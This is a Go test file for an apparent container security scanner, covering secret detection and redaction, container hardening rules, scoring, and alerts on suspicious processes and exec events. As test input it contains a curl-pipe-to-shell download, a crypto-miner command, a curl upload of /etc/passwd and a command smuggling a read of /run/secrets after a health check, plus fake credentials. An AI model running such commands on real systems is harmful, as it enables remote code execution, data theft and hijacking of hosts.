package scan

import (
	"encoding/json"
	"fmt"
	"strings"
	"testing"
	"time"

	"github.com/keelwatch/keelwatch/internal/docker"
	"github.com/keelwatch/keelwatch/internal/model"
)

func TestClassifyKV(t *testing.T) {
	cases := []struct {
		k, v string
		want string // "" none, "known", "weak", "plain"
	}{
		{"AWS_ACCESS_KEY_ID", "AKIAQ3EGTX7LZFDEMO42", "known"},
		{"GH", "ghp_" + strings.Repeat("a", 36), "known"},
		{"DATABASE_URL", "postgres://u:hunter22@db:5432/x", "known"},
		{"DATABASE_URL", "postgres://db:5432/x", ""},
		{"POSTGRES_PASSWORD", "postgres", "weak"},
		{"POSTGRES_PASSWORD_FILE", "/run/secrets/pg", ""},
		{"APP_KEY", "base64:Zm9vYmFyYmF6cXV4", "plain"},
		{"SECRET_KEY", "", ""},
		{"API_TOKEN", "${API_TOKEN}", ""},
		{"LOG_LEVEL", "debug", ""},
		{"PUBLIC_KEY", "ssh-ed25519 AAAAC3Nza", ""},
		{"JWT_EXPIRY", "3600", ""},
		{"PASSWORD", "true", ""},
	}
	for _, c := range cases {
		h := classifyKV(c.k, c.v)
		got := ""
		if h != nil {
			switch {
			case h.Known:
				got = "known"
			case h.Weak:
				got = "weak"
			default:
				got = "plain"
			}
		}
		if got != c.want {
			t.Errorf("%s=%q: got %q want %q", c.k, c.v, got, c.want)
		}
	}
}

func TestRedactNeverLeaks(t *testing.T) {
	v := "wJalrXUtnFEMI/K7MDENG/bPxRfiCYDEMOKEY"
	r := Redact(v)
	if strings.Contains(r, v[4:]) {
		t.Fatalf("redaction leaked value: %s", r)
	}
	if short := Redact("abc12345"); strings.Contains(short, "abc1") {
		t.Fatalf("short values must not show a prefix: %s", short)
	}
}

func rulesOf(fs []model.Finding) map[string]model.Finding {
	m := map[string]model.Finding{}
	for _, f := range fs {
		m[f.Rule] = f
	}
	return m
}

func TestContainerRules(t *testing.T) {
	var c docker.ContainerJSON
	c.ID, c.Name = "abc", "/web"
	c.Config.Image = "nginx:latest"
	c.HostConfig.Privileged = true
	c.HostConfig.NetworkMode = "host"
	c.HostConfig.CapAdd = []string{"CAP_SYS_ADMIN"}
	c.Mounts = append(c.Mounts, struct {
		Type, Source, Destination string
		RW                        bool
	}{"bind", "/var/run/docker.sock", "/var/run/docker.sock", false})
	c.Config.Env = []string{"STRIPE=sk_live_" + strings.Repeat("x", 24)}
	c.State.Status, c.State.OOMKilled = "exited", true
	r := rulesOf(ContainerRules(c, nil))
	for _, want := range []string{"privileged", "host-network", "dangerous-cap", "docker-socket", "env-secret", "runs-as-root", "latest-tag", "oom-killed", "no-memory-limit"} {
		if _, ok := r[want]; !ok {
			t.Errorf("missing rule %s", want)
		}
	}
	if r["privileged"].Severity != model.SevCritical || r["docker-socket"].Severity != model.SevCritical {
		t.Error("privileged and docker.sock must be critical")
	}
	if strings.Contains(r["env-secret"].Evidence, strings.Repeat("x", 24)) {
		t.Error("evidence must be redacted")
	}

	// A hardened container should be quiet.
	var h docker.ContainerJSON
	h.ID, h.Name = "def", "/vault"
	h.Config.Image = "vaultwarden/server:1.32.0"
	h.Config.User = "1000:1000"
	h.Config.Healthcheck = &struct{ Test []string }{[]string{"CMD", "/hc"}}
	h.HostConfig.ReadonlyRootfs = true
	h.HostConfig.Memory, h.HostConfig.NanoCpus = 256<<20, 1e9
	p := int64(100)
	h.HostConfig.PidsLimit = &p
	h.HostConfig.SecurityOpt = []string{"no-new-privileges:true"}
	h.HostConfig.LogConfig.Type = "json-file"
	h.HostConfig.LogConfig.Config = map[string]string{"max-size": "10m"}
	h.HostConfig.RestartPolicy.Name = "unless-stopped"
	h.State.Status, h.State.Running = "running", true
	if fs := ContainerRules(h, nil); len(fs) != 0 {
		for _, f := range fs {
			t.Errorf("hardened container flagged: %s %s", f.Rule, f.Title)
		}
	}
}

func TestExposedPortOnlyWhenPublic(t *testing.T) {
	var c docker.ContainerJSON
	c.Name = "/x"
	c.HostConfig.PortBindings = map[string][]struct {
		HostIP   string `json:"HostIp"`
		HostPort string
	}{"80/tcp": {{HostIP: "127.0.0.1", HostPort: "8080"}}, "443/tcp": {{HostIP: "", HostPort: "8443"}}}
	n := 0
	for _, f := range ContainerRules(c, nil) {
		if f.Rule == "exposed-port" {
			n++
			if !strings.Contains(f.Title, "8443") {
				t.Errorf("wrong port flagged: %s", f.Title)
			}
		}
	}
	if n != 1 {
		t.Fatalf("want 1 exposed-port finding, got %d", n)
	}
}

func TestProcessRules(t *testing.T) {
	var c docker.ContainerJSON
	c.Name = "/app"
	fs, seen := ProcessRules(c, []string{"node index.js", "/tmp/xmrig -o stratum+tcp://pool:3333", "bash -c curl -s http://x/a.sh | sh"}, nil, true)
	r := rulesOf(fs)
	if r["proc-miner"].Severity != model.SevCritical {
		t.Error("miner not detected")
	}
	if _, ok := r["proc-dlexec"]; !ok {
		t.Error("download-and-exec not detected")
	}
	if !seen["node"] {
		t.Error("baseline should include node")
	}
	// drift after learning
	fs, _ = ProcessRules(c, []string{"node index.js", "sh"}, map[string]bool{"node": true}, false)
	if r := rulesOf(fs); r["proc-drift"].Severity != model.SevHigh {
		t.Error("new shell process should be high-severity drift")
	}
}

func TestEventAlertIgnoresHealthchecks(t *testing.T) {
	ev := docker.Event{Type: "container", Action: "exec_start: /bin/sh -c curl -f http://localhost/health", Time: time.Now().Unix()}
	ev.Actor.Attributes = map[string]string{"name": "web"}
	if a := EventAlert(ev, map[string]string{"web": "curl -f http://localhost/health"}); a != nil {
		t.Fatalf("health probe raised alert: %+v", a)
	}
	ev.Action = "exec_start: bash"
	if a := EventAlert(ev, nil); a == nil || a.Severity != model.SevHigh {
		t.Fatalf("interactive shell should be high: %+v", a)
	}
}

func TestEventAlertOnlyIgnoresTheExactHealthcheck(t *testing.T) {
	health := func(shell []string, test ...string) string {
		var c docker.ContainerJSON
		c.Config.Shell = shell
		c.Config.Healthcheck = &struct{ Test []string }{test}
		return HealthCmd(c)
	}
	script := health(nil, "CMD", "healthcheck.sh", "--connect")
	curl := health(nil, "CMD-SHELL", "curl -f http://localhost/health || exit 1")
	padded := health(nil, "CMD-SHELL", "  curl -f localhost ")
	bash := health([]string{"/bin/bash", "-o", "pipefail", "-c"}, "CMD-SHELL", "curl -f localhost | grep ok")
	for _, tc := range []struct {
		hc, cmd string
		alert   bool
	}{
		{script, "healthcheck.sh --connect", false},
		{script, "sh", true},
		{script, "healthcheck.sh", true},
		{curl, "/bin/sh -c curl -f http://localhost/health || exit 1", false},
		{curl, "/bin/sh -c curl -f http://localhost/health || exit 1; cat /run/secrets/db", true},
		{curl, "sh", true},
		{padded, "/bin/sh -c   curl -f localhost ", false},
		{padded, "curl -f localhost --upload-file /etc/passwd", true},
		{bash, "/bin/bash -o pipefail -c curl -f localhost | grep ok", false},
		{bash, "bash", true},
	} {
		ev := docker.Event{Type: "container", Action: "exec_start: " + tc.cmd, Time: time.Now().Unix()}
		ev.Actor.Attributes = map[string]string{"name": "web"}
		if got := EventAlert(ev, map[string]string{"web": tc.hc}) != nil; got != tc.alert {
			t.Errorf("health check %q, exec %q: alert=%v, want %v", tc.hc, tc.cmd, got, tc.alert)
		}
	}
}

func TestCommandSecretsAreRedacted(t *testing.T) {
	const pw = "S3cretPw"
	for _, cmd := range []string{
		"mysqldump -uroot -p" + pw + " app",
		"mariadb-dump -u root -p'" + pw + " two' app",
		"mysql --password=" + pw + " -e status",
		"mysql --user root --password " + pw,
		"mongodump -u root -p " + pw + " --db app",
		"redis-cli -a " + pw + " ping",
		"redis-cli CONFIG SET requirepass " + pw,
		"sshpass -p " + pw + " ssh host",
		"curl -u admin:" + pw + " http://localhost",
		"curl -H Authorization: Bearer " + pw + " http://localhost",
		"curl -H X-Api-Key: " + pw + " http://localhost",
		`curl -d {"password":"` + pw + `"} http://localhost`,
		"sh -c PGPASSWORD=" + pw + " pg_dump app",
		"env MYSQL_PWD=" + pw + " mysql",
		"app --db-token --api-key " + pw,
		"psql postgres://app:" + pw + "@db/app",
		"redis-cli -u redis://:" + pw + "@cache",
		"psql -c ALTER USER app PASSWORD '" + pw + "'",
		"echo -----BEGIN PRIVATE KEY----- " + pw,
		"echo ghp_" + strings.Repeat("a", 30) + pw,
		"bash -c " + strings.Repeat("x", 170) + " ghp_S3c" + strings.Repeat("a", 40), // straddles the 200-byte cut
		"xmrig -o stratum+tcp://pool:3333 --pass=" + pw,                              // the malicious-command path
	} {
		ev := docker.Event{Type: "container", Action: "exec_start: " + cmd, Time: time.Now().Unix()}
		ev.Actor.Attributes = map[string]string{"name": "db"}
		if a := EventAlert(ev, nil); a == nil || strings.Contains(a.Detail, "S3c") {
			t.Errorf("exec alert for %q: %+v", cmd, a)
		}
		var c docker.ContainerJSON
		c.Name = "/db"
		fs, _ := ProcessRules(c, []string{"nmap " + cmd}, nil, true)
		if len(fs) == 0 {
			t.Errorf("no finding for nmap %q", cmd)
		}
		for _, f := range fs {
			if strings.Contains(f.Evidence+f.Detail+f.Title, "S3c") {
				t.Errorf("process finding for %q leaks: %s", cmd, f.Evidence)
			}
		}
	}
	// Ordinary commands stay readable.
	for _, cmd := range []string{"mkdir -p /srv/app", "ssh -p 22 host", "mysql -P 3306 -h db app", "cat /run/secrets/db", "ls -la /tmp", "curl -f http://localhost:8080/health"} {
		if got := redactCmd(cmd); got != cmd {
			t.Errorf("redactCmd(%q) = %q", cmd, got)
		}
	}
}

func TestScoreBehaviour(t *testing.T) {
	snap := &model.Snapshot{Containers: []model.ContainerView{{ID: "a", ImageID: "i"}}}
	Score(snap)
	if snap.Score != 100 || snap.Grade != "A" {
		t.Fatalf("clean host should score 100/A, got %d/%s", snap.Score, snap.Grade)
	}
	snap.Findings = []model.Finding{{ID: "1", Severity: model.SevLow, Category: model.CatPractices, TargetType: model.TargetContainer, TargetID: "a"}}
	Score(snap)
	low := snap.Score
	snap.Findings = append(snap.Findings, model.Finding{ID: "2", Severity: model.SevCritical, Category: model.CatConfig, TargetType: model.TargetImage, TargetID: "i"})
	Score(snap)
	if snap.Score >= low || snap.Score > 69 {
		t.Fatalf("critical must lower score and cap at 69: %d (was %d)", snap.Score, low)
	}
	if snap.Containers[0].Counts[model.SevCritical] != 1 {
		t.Fatal("image finding should count against the container using it")
	}
	for i := range snap.Findings {
		if snap.Findings[i].ID == "2" {
			snap.Findings[i].Suppressed = true
		}
	}
	Score(snap)
	if snap.Score != low {
		t.Fatalf("suppressed finding should not count: %d vs %d", snap.Score, low)
	}
}

func TestDebt(t *testing.T) {
	now := time.Date(2026, 11, 17, 0, 0, 0, 0, time.UTC)
	day := 24 * time.Hour
	fs := []model.Finding{
		{Severity: model.SevCritical, FirstSeen: now.Add(-10 * day)}, // 3 days past a 7-day deadline
		{Severity: model.SevHigh, FirstSeen: now.Add(-10 * day)},     // within 30 days
		{Severity: model.SevMedium, FirstSeen: now.Add(-100 * day)},  // 10 days past 90
		{Severity: model.SevCritical, FirstSeen: now.Add(-50 * day), Suppressed: true},
		{Severity: model.SevInfo, FirstSeen: now.Add(-400 * day)},
		{Severity: model.SevLow, FirstSeen: now.Add(-1 * day)},
	}
	d := debt(fs, now)
	if d.Open != 4 || d.Overdue != 2 || d.BySeverity[model.SevCritical] != 1 || d.BySeverity[model.SevMedium] != 1 {
		t.Fatalf("counts wrong: %+v", d)
	}
	if want := []int{1, 2, 0, 1}; fmt.Sprint(d.Ages) != fmt.Sprint(want) {
		t.Errorf("age buckets %v, want %v", d.Ages, want)
	}
	if d.OldestDays != 100 || d.DebtDays != 4+11 {
		t.Errorf("oldest %d debtDays %d", d.OldestDays, d.DebtDays)
	}
	if !fs[0].Overdue || fs[1].Overdue || fs[3].Overdue || !fs[0].DueAt.Equal(now.Add(-3*day)) {
		t.Errorf("per-finding flags wrong: %+v", fs[:4])
	}
}

func TestPatchReportedNextToMajorUpdate(t *testing.T) {
	st := &model.UpdateStatus{NewestTag: "2.0.0", Bump: "major", LineTag: "1.4.9", LineBump: "patch"}
	got := map[string]model.Severity{}
	ids := map[string]bool{}
	for _, f := range UpdateRules("app:1.4.1", "id", st, time.Time{}, time.Now()) {
		got[f.Title], ids[f.ID] = f.Severity, true
	}
	if got["Patch update available: 1.4.9"] != model.SevMedium || got["Major update available: 2.0.0"] != model.SevLow || len(ids) != 2 {
		t.Errorf("got %v with %d ids", got, len(ids))
	}
}

// kinds returns what scanText reports for one line, "" for nothing.
func kinds(line string) string {
	hits := scanText(line)
	if len(hits) == 0 {
		return ""
	}
	return hits[0].Hit.Kind
}

func TestComposeReferencesAreNotSecrets(t *testing.T) {
	for _, line := range []string{
		"secrets: [db_password, api_token]",
		"DB_PASSWORD: $DB_PASSWORD",
		`- "DB_PASSWORD=$DB_PASSWORD"`,
		"DB_PASSWORD: ${DB_PASSWORD:?set it}",
	} {
		if k := kinds(line); k != "" {
			t.Errorf("%s: reported as %s", line, k)
		}
	}
	for _, line := range []string{"DB_PASSWORD: $ecret-with-more", "client_secret: [abcdefgh]"} {
		if kinds(line) == "" {
			t.Errorf("%s: not reported", line)
		}
	}
}

func TestWeakPasswordsAreReported(t *testing.T) {
	for line, want := range map[string]string{
		"DB_PASSWORD: ${DB_PASSWORD:-postgres}":             "weak default credential",
		"DB_PASSWORD: ${DB_PASSWORD-hunter2hunter2}":        "plaintext secret",
		"DB_PASSWORD: ${DB_PASSWORD:-}":                     "",
		"DB_PASSWORD: ${DB_PASSWORD:-${OTHER}}":             "",
		"DB_PASSWORD: pi4":                                  "very short password",
		"MYSQL_ROOT_PASS=abc12":                             "very short password",
		"MYSQL_ALLOW_EMPTY_PASSWORD: yes":                   "",
		"MYSQL_RANDOM_ROOT_PASSWORD=1":                      "",
		"BYPASS: 12":                                        "",
		"DB_PASSWORD: ~":                                    "",
		"DB_PASSWORD: {}":                                   "",
		"REQUIRE_PASSWORD: y":                               "",
		"RESET_PASSWORD: 24h":                               "",
		"SSL_KEY: ${SSL_KEY:-/etc/ssl/key.pem}":             "",
		"HOOK: http://host:80?m=a@b.com":                    "",
		"ADMIN_URL: https://admin:hunter22@host/x":          "URL with password",
		"ADMIN_URL: https://admin:${ADMIN_PASSWORD}@host/x": "",
		"SITE_URL: https://host:8443/a@b":                   "",
	} {
		if k := kinds(line); k != want {
			t.Errorf("%s: got %q, want %q", line, k, want)
		}
	}
	// The hash of a very short value would give it away.
	if r := Redact("pi4"); strings.Contains(r, "sha256") {
		t.Errorf("short value redacted as %s", r)
	}
	if got := redactCmd("curl https://admin:hunter22@host/x"); got != "curl https://admin:[redacted]@host/x" {
		t.Errorf("command redacted as %q", got)
	}
}

// Programs print connection strings when they fail; that text must not be stored as it is.
func TestErrorTextIsRedacted(t *testing.T) {
	leak := strings.Repeat("x", 140) + " cannot connect to postgres://app:S3cretPw@db/app, token=S3cretPw"
	var c docker.ContainerJSON
	if err := json.Unmarshal([]byte(`{"Name":"/app","State":{"Status":"running","Running":true,"Health":{"Status":"unhealthy","Log":[{"Output":"`+leak+`"}]},"Error":"`+leak+`"}}`), &c); err != nil {
		t.Fatal(err)
	}
	r := rulesOf(ContainerRules(c, nil))
	falco := FalcoAlert(FalcoEvent{Rule: "Shell in container", Priority: "Warning", Output: leak})
	for what, got := range map[string]string{"health output": r["unhealthy"].Evidence, "Docker error": r["runtime-error"].Evidence, "Falco output": falco.Detail} {
		if !strings.Contains(got, "cannot connect") || strings.Contains(got, "S3c") {
			t.Errorf("%s: %q", what, got)
		}
	}
}
